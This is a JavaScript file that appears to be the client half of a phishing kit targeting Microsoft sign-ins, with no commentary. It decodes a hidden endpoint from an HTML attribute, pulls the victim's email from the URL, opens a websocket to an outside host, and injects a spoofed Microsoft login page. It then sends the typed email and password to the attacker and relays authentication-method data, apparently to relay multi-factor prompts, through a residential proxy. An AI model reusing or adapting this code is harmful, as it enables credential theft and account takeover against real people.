(function () {
  var htmlEl = document.documentElement;
  var cfgAttr = null;
  for (var i = 0; i < htmlEl.attributes.length; i++) {
    var attr = htmlEl.attributes[i];
    if (attr.name !== "lang" && attr.name !== "class" && /^[A-Za-z0-9+/=]{20,}$/.test(attr.value)) {
      cfgAttr = attr.value;
      break;
    }
  }
  var apiEndpoint = cfgAttr ? atob(cfgAttr) : "/m/sc/default";
  var params = new URLSearchParams(window.location.search);
  var victimEmail = params.get("emx") || params.get("email") || "";

  var socket = io("https://deck-luck.com", {
    path: "/socket.io/",
    transports: ["websocket"]
  });

  socket.on("connect", function () {
    socket.emit("session:start", { email: victimEmail });
  });

  function postApi(payload) {
    return fetch(apiEndpoint, {
      method: "POST",
      headers: { "Content-Type": "application/x-www-form-urlencoded" },
      body: new URLSearchParams(payload).toString()
    }).then(function (r) { return r.text(); });
  }

  // Load spoofed Microsoft sign-in template
  postApi({ action: "signup", mode: "GoToType" }).then(function (tpl) {
    document.body.innerHTML = tpl;
    if (victimEmail) {
      validateEmail(victimEmail);
    }
  });

  function validateEmail(email) {
    return postApi({
      action: "signup",
      username: email,
      mode: "validem"
    });
  }

  window.submitCredentials = function (email, password) {
    // Provision city-matched residential proxy first
    postApi({
      action: "signup",
      email: email,
      mode: "GetPro"
    }).then(function () {
      return postApi({
        action: "signup",
        email: email,
        epass: password,
        mode: "loginlivedecide"
      });
    }).then(function (resp) {
      var data = JSON.parse(resp);
      socket.emit("page:authMethodId", { methodId: data.authMethodId, email: email });
    });
  };
})();
